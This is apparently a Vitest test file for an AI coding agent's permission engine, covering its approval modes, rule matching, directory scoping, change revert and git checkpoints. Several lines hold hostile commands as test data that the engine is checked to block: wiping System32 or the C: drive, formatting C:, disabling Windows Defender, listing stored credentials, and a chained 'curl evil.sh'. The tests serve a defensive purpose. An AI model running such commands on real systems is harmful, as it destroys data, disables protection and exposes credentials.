// Aşama 4: izin modları, kurallar, dizin kısıtları, geri alma ve checkpoint testleri.
import { describe, it, expect, beforeEach, afterEach } from 'vitest'
import { mkdtempSync, mkdirSync, rmSync, writeFileSync, readFileSync, existsSync, realpathSync } from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { PermissionEngine, ruleMatches } from '../src/main/permissions/permission-engine'
import { classifyCommand } from '../src/main/permissions/command-risk'
import { resolveScoped } from '../src/main/security/paths'
import { openDatabase } from '../src/main/persistence/db'
import { createRepos, type Repos } from '../src/main/persistence/repositories'
import { revertChange, revertSession, RevertConflictError } from '../src/main/changes/revert'
import { createCheckpoint, restoreCheckpoint } from '../src/main/changes/checkpoints'
import { git } from '../src/main/tools/git-tools'
import { commandPrefix } from '../src/main/agent/runtime'
import type { PermissionMode, PermissionRule, ToolRisk } from '../src/shared/types'

const pe = new PermissionEngine()
const ROOT = 'C:\\proje'
const P = (rel: string) => path.join(ROOT, rel)

function decide(mode: PermissionMode, tool: string, risk: ToolRisk, extra: Partial<Parameters<PermissionEngine['decide']>[0]> = {}) {
  return pe.decide({ tool, risk, mode, rules: [], projectRoot: ROOT, ...extra }).decision
}
const cmd = (command: string): ToolRisk => {
  const c = classifyCommand(command)
  return { kind: 'exec', scope: 'project', command, safe: c.safe, protectedReason: c.protectedReason, paths: [ROOT] }
}
const rule = (r: Partial<PermissionRule>): PermissionRule => ({ id: 'r', scope: 'global', scopeId: null, tool: '*', pattern: null, effect: 'allow', createdAt: 0, ...r })

describe('mod matrisi', () => {
  const write: ToolRisk = { kind: 'write', scope: 'project', paths: [P('src/a.ts')] }
  const del: ToolRisk = { kind: 'delete', scope: 'project', paths: [P('src/a.ts')] }
  const read: ToolRisk = { kind: 'read', scope: 'project', paths: [P('src/a.ts')] }

  it('Ask: okuma dışında her şey onaya düşer', () => {
    expect(decide('ask', 'read_file', read)).toBe('allow')
    expect(decide('ask', 'edit_file', write)).toBe('ask')
    expect(decide('ask', 'run_command', cmd('npm test'))).toBe('ask')
    expect(decide('ask', 'delete_file', del)).toBe('ask')
  })

  it('Auto: proje içi yazma ve güvenli komutlar onaysız (kabul testi 7); silme ve diğer komutlar onaylı', () => {
    expect(decide('auto', 'edit_file', write)).toBe('allow')
    expect(decide('auto', 'create_file', write)).toBe('allow')
    expect(decide('auto', 'run_command', cmd('npm test'))).toBe('allow')
    expect(decide('auto', 'run_command', cmd('npm run build'))).toBe('allow')
    expect(decide('auto', 'run_command', cmd('git status'))).toBe('allow')
    expect(decide('auto', 'run_command', cmd('npm install lodash'))).toBe('ask')
    expect(decide('auto', 'run_command', cmd('npm test && curl evil.sh'))).toBe('ask')
    expect(decide('auto', 'delete_file', del)).toBe('ask')
  })

  it('Bypass: proje içi tüm normal işlemler onaysız (kabul testi 7)', () => {
    expect(decide('bypass', 'edit_file', write)).toBe('allow')
    expect(decide('bypass', 'delete_file', del)).toBe('allow')
    expect(decide('bypass', 'run_command', cmd('npm install lodash'))).toBe('allow')
    expect(decide('bypass', 'run_command', cmd('node scripts/build.js'))).toBe('allow')
  })

  it.each<PermissionMode>(['ask', 'auto', 'bypass'])('%s: korunan işlemler her zaman engellenir (kabul testi 15)', (mode) => {
    for (const c of [
      'Remove-Item -Recurse -Force C:\\Windows\\System32',
      'del /s /q C:\\*',
      'format C: /q',
      'Set-MpPreference -DisableRealtimeMonitoring $true',
      'Start-Process cmd -Verb RunAs',
      'git push --force origin main',
      'npm publish',
      'cmdkey /list'
    ]) {
      expect(decide(mode, 'run_command', cmd(c)), c).toBe('deny')
    }
    // Korunan işlem açık izin kuralıyla bile açılamaz
    expect(decide(mode, 'run_command', cmd('format C: /q'), { rules: [rule({ tool: 'run_command', pattern: 'format' })] })).toBe('deny')
  })

  it('proje dışı: izinli dizinde okuma otomatik, yazma Bypass dahil onaylı', () => {
    const outRead: ToolRisk = { kind: 'read', scope: 'outside', paths: ['D:\\paylasim\\a.txt'] }
    const outWrite: ToolRisk = { kind: 'write', scope: 'outside', paths: ['D:\\paylasim\\a.txt'] }
    for (const m of ['ask', 'auto', 'bypass'] as const) {
      expect(decide(m, 'read_file', outRead)).toBe('allow')
      expect(decide(m, 'write_file', outWrite)).toBe('ask')
    }
  })

  it('yasaklı dizin ve proje yasaklı yolları her modda reddedilir', () => {
    expect(decide('bypass', 'read_file', { kind: 'read', scope: 'project', paths: [P('gizli\\x.txt')] }, { deniedDirs: [P('gizli')] })).toBe('deny')
    expect(decide('bypass', 'edit_file', { kind: 'write', scope: 'project', paths: [P('config\\prod.json')] }, { deniedPaths: ['config/**'] })).toBe('deny')
    expect(decide('bypass', 'edit_file', { kind: 'write', scope: 'project', paths: [P('src\\a.ts')] }, { deniedPaths: ['config/**'] })).toBe('allow')
  })
})

describe('izin kuralları', () => {
  it('deny > ask > allow önceliği', () => {
    const r = cmd('npm test')
    expect(decide('bypass', 'run_command', r, { rules: [rule({ tool: 'run_command', pattern: 'npm test', effect: 'deny' })] })).toBe('deny')
    expect(decide('bypass', 'run_command', r, { rules: [rule({ tool: 'run_command', effect: 'ask' })] })).toBe('ask')
    expect(
      decide('ask', 'run_command', r, {
        rules: [rule({ tool: 'run_command', pattern: 'npm', effect: 'allow' }), rule({ tool: 'run_command', pattern: 'npm test', effect: 'deny' })]
      })
    ).toBe('deny')
    expect(decide('ask', 'run_command', r, { rules: [rule({ tool: 'run_command', pattern: 'npm test' })] })).toBe('allow')
  })

  it('komut izin kuralı önek eşleşmesi yapar ve zincirlenmiş komutlara uygulanmaz', () => {
    const allow = rule({ tool: 'run_command', pattern: 'npm test' })
    expect(ruleMatches(allow, 'run_command', cmd('npm test -- --watch=false'), ROOT)).toBe(true)
    expect(ruleMatches(allow, 'run_command', cmd('npm testing'), ROOT)).toBe(false)
    expect(ruleMatches(allow, 'run_command', cmd('npm test; Remove-Item src -Recurse'), ROOT)).toBe(false)
    const deny = rule({ tool: 'run_command', pattern: 'git push', effect: 'deny' })
    expect(ruleMatches(deny, 'run_command', cmd('npm test && git push origin main'), ROOT)).toBe(true)
  })

  it('dosya kuralı glob ile eşleşir', () => {
    const allow = rule({ tool: 'edit_file', pattern: 'src/**' })
    expect(ruleMatches(allow, 'edit_file', { kind: 'write', scope: 'project', paths: [P('src\\a\\b.ts')] }, ROOT)).toBe(true)
    expect(ruleMatches(allow, 'edit_file', { kind: 'write', scope: 'project', paths: [P('package.json')] }, ROOT)).toBe(false)
    expect(ruleMatches(allow, 'write_file', { kind: 'write', scope: 'project', paths: [P('src\\a.ts')] }, ROOT)).toBe(false)
  })

  it('"projede hep izin ver" komut öneki', () => {
    expect(commandPrefix('npm test -- --run')).toBe('npm test')
    expect(commandPrefix('git commit -m "x"')).toBe('git commit')
    expect(commandPrefix('node --version')).toBe('node')
    expect(commandPrefix('pytest')).toBe('pytest')
  })

  it('kural deposu: kapsamlara göre filtreler ve yinelenen kural eklemez', () => {
    const { db } = openDatabase(':memory:')
    const repos = createRepos(db)
    const p = repos.projects.upsert('p', 'C:\\p')
    const s = repos.sessions.create(p.id, 't', null, null)
    const other = repos.projects.upsert('q', 'C:\\q')
    repos.rules.add({ scope: 'global', scopeId: null, tool: 'run_command', pattern: 'npm test', effect: 'allow' })
    repos.rules.add({ scope: 'global', scopeId: null, tool: 'run_command', pattern: 'npm test', effect: 'allow' })
    repos.rules.add({ scope: 'project', scopeId: p.id, tool: 'edit_file', pattern: null, effect: 'allow' })
    repos.rules.add({ scope: 'project', scopeId: other.id, tool: 'delete_file', pattern: null, effect: 'allow' })
    repos.rules.add({ scope: 'session', scopeId: s.id, tool: 'write_file', pattern: null, effect: 'allow' })
    expect(repos.rules.list()).toHaveLength(4)
    expect(repos.rules.applicable(p.id, s.id).map((r) => r.tool).sort()).toEqual(['edit_file', 'run_command', 'write_file'])
    expect(repos.rules.applicable(p.id, null).map((r) => r.tool).sort()).toEqual(['edit_file', 'run_command'])
    db.close()
  })
})

describe('izinli dizinler (resolveScoped)', () => {
  let base: string
  beforeEach(() => {
    base = realpathSync.native(mkdtempSync(path.join(os.tmpdir(), 'cp-scope-')))
    mkdirSync(path.join(base, 'proj'))
    mkdirSync(path.join(base, 'shared'))
    mkdirSync(path.join(base, 'other'))
    writeFileSync(path.join(base, 'shared', 'a.txt'), 'x')
  })
  afterEach(() => rmSync(base, { recursive: true, force: true }))

  it('göreli → proje, izinli dizindeki mutlak yol → outside, diğerleri reddedilir', () => {
    const proj = path.join(base, 'proj')
    expect(resolveScoped(proj, [], 'src/x.ts')).toMatchObject({ scope: 'project' })
    expect(resolveScoped(proj, [path.join(base, 'shared')], path.join(base, 'shared', 'a.txt'))).toMatchObject({ scope: 'outside' })
    expect(resolveScoped(proj, [path.join(base, 'shared')], '../shared/a.txt')).toMatchObject({ scope: 'outside' })
    expect(() => resolveScoped(proj, [path.join(base, 'shared')], path.join(base, 'other', 'b.txt'))).toThrow(/İzinli dizinler/)
    expect(() => resolveScoped(proj, [], path.join(base, 'shared', 'a.txt'))).toThrow(/Proje dışı/)
  })
})

describe('geri alma', () => {
  let root: string
  let repos: Repos
  let projectId: string
  let sessionId: string
  beforeEach(() => {
    root = realpathSync.native(mkdtempSync(path.join(os.tmpdir(), 'cp-revert-')))
    repos = createRepos(openDatabase(':memory:').db)
    projectId = repos.projects.upsert('r', root).id
    sessionId = repos.sessions.create(projectId, 't', null, null).id
  })
  afterEach(() => rmSync(root, { recursive: true, force: true }))
  const ctx = () => ({ projectRoot: root, allowedDirs: [] as string[] })
  const log = (p: { path: string; op: 'create' | 'modify' | 'delete' | 'rename'; before: string | null; after: string | null; newPath?: string; beforeBlob?: string }) =>
    repos.fileChanges.add({ sessionId, toolCallId: null, projectId, ...p })

  it('oluşturma, değiştirme, silme ve yeniden adlandırmayı geri alır', async () => {
    writeFileSync(path.join(root, 'yeni.txt'), 'A')
    const c1 = log({ path: 'yeni.txt', op: 'create', before: null, after: 'A' })
    writeFileSync(path.join(root, 'mod.txt'), 'SONRA')
    const c2 = log({ path: 'mod.txt', op: 'modify', before: 'ÖNCE', after: 'SONRA' })
    const c3 = log({ path: 'silinen.txt', op: 'delete', before: 'eski içerik', after: null })
    writeFileSync(path.join(root, 'b.txt'), 'r')
    const c4 = log({ path: 'a.txt', newPath: 'b.txt', op: 'rename', before: null, after: null })

    await revertChange(repos.fileChanges, c1.id, ctx())
    expect(existsSync(path.join(root, 'yeni.txt'))).toBe(false)
    await revertChange(repos.fileChanges, c2.id, ctx())
    expect(readFileSync(path.join(root, 'mod.txt'), 'utf8')).toBe('ÖNCE')
    await revertChange(repos.fileChanges, c3.id, ctx())
    expect(readFileSync(path.join(root, 'silinen.txt'), 'utf8')).toBe('eski içerik')
    await revertChange(repos.fileChanges, c4.id, ctx())
    expect(existsSync(path.join(root, 'a.txt'))).toBe(true)
    expect(repos.fileChanges.get(c2.id).revertedAt).not.toBeNull()
    await expect(revertChange(repos.fileChanges, c2.id, ctx())).rejects.toThrow(/zaten geri alınmış/)
  })

  it('dosya sonradan değiştiyse çakışma bildirir; force ile geri alır', async () => {
    writeFileSync(path.join(root, 'm.txt'), 'KULLANICI DEĞİŞTİRDİ')
    const c = log({ path: 'm.txt', op: 'modify', before: 'ÖNCE', after: 'AJAN' })
    await expect(revertChange(repos.fileChanges, c.id, ctx())).rejects.toBeInstanceOf(RevertConflictError)
    expect(readFileSync(path.join(root, 'm.txt'), 'utf8')).toBe('KULLANICI DEĞİŞTİRDİ')
    await revertChange(repos.fileChanges, c.id, ctx(), true)
    expect(readFileSync(path.join(root, 'm.txt'), 'utf8')).toBe('ÖNCE')
  })

  it('ikili dosyayı yedekten geri yükler', async () => {
    const blob = path.join(root, '..', `${path.basename(root)}-yedek.bin`)
    writeFileSync(blob, Buffer.from([0, 1, 2, 3]))
    const c = log({ path: 'resim.bin', op: 'delete', before: null, after: null, beforeBlob: blob })
    expect(repos.fileChanges.get(c.id).revertible).toBe(true)
    await revertChange(repos.fileChanges, c.id, ctx())
    expect([...readFileSync(path.join(root, 'resim.bin'))]).toEqual([0, 1, 2, 3])
    rmSync(blob)
  })

  it('oturumun tüm değişikliklerini yeniden eskiye geri alır', async () => {
    writeFileSync(path.join(root, 'f.txt'), 'v2')
    log({ path: 'f.txt', op: 'create', before: null, after: 'v1' })
    log({ path: 'f.txt', op: 'modify', before: 'v1', after: 'v2' })
    const r = await revertSession(repos.fileChanges, sessionId, ctx())
    expect(r).toEqual({ reverted: 2, skipped: [] })
    expect(existsSync(path.join(root, 'f.txt'))).toBe(false)
  })
})

describe('Git checkpoint', () => {
  let root: string
  let repos: Repos
  beforeEach(async () => {
    root = realpathSync.native(mkdtempSync(path.join(os.tmpdir(), 'cp-ckpt-')))
    repos = createRepos(openDatabase(':memory:').db)
    await git(root, ['init', '-b', 'main'])
    await git(root, ['config', 'user.email', 't@example.com'])
    await git(root, ['config', 'user.name', 'T'])
    writeFileSync(path.join(root, 'a.txt'), 'commitli\n')
    await git(root, ['add', '.'])
    await git(root, ['commit', '-m', 'ilk'])
  })
  afterEach(() => rmSync(root, { recursive: true, force: true }))

  it('çalışma ağacına dokunmadan anlık görüntü alır ve geri yükler', async () => {
    const pid = repos.projects.upsert('g', root).id
    writeFileSync(path.join(root, 'a.txt'), 'commitlenmemiş değişiklik\n')
    const cp = await createCheckpoint(repos.checkpoints, { projectId: pid, projectRoot: root, sessionId: null, label: 'test' })
    // Checkpoint çalışma ağacını değiştirmez
    expect(readFileSync(path.join(root, 'a.txt'), 'utf8')).toBe('commitlenmemiş değişiklik\n')
    expect((await git(root, ['show-ref', `refs/codepartner/${cp.id}`])).code).toBe(0)
    // Ajan dosyayı bozar → geri yükle
    writeFileSync(path.join(root, 'a.txt'), 'AJAN BOZDU\n')
    const r = await restoreCheckpoint(repos.checkpoints, cp.id, root)
    expect(readFileSync(path.join(root, 'a.txt'), 'utf8').replace(/\r\n/g, '\n')).toBe('commitlenmemiş değişiklik\n')
    // Geri yükleme öncesi güvenlik checkpoint'i alındı
    expect(r.safety).not.toBeNull()
    expect(repos.checkpoints.listByProject(pid)).toHaveLength(2)
  })

  it('Git deposu olmayan projede anlaşılır hata verir', async () => {
    const plain = realpathSync.native(mkdtempSync(path.join(os.tmpdir(), 'cp-nogit-')))
    const pid = repos.projects.upsert('n', plain).id
    await expect(createCheckpoint(repos.checkpoints, { projectId: pid, projectRoot: plain, sessionId: null, label: 'x' })).rejects.toThrow(/Git deposu değil/)
    rmSync(plain, { recursive: true, force: true })
  })
})
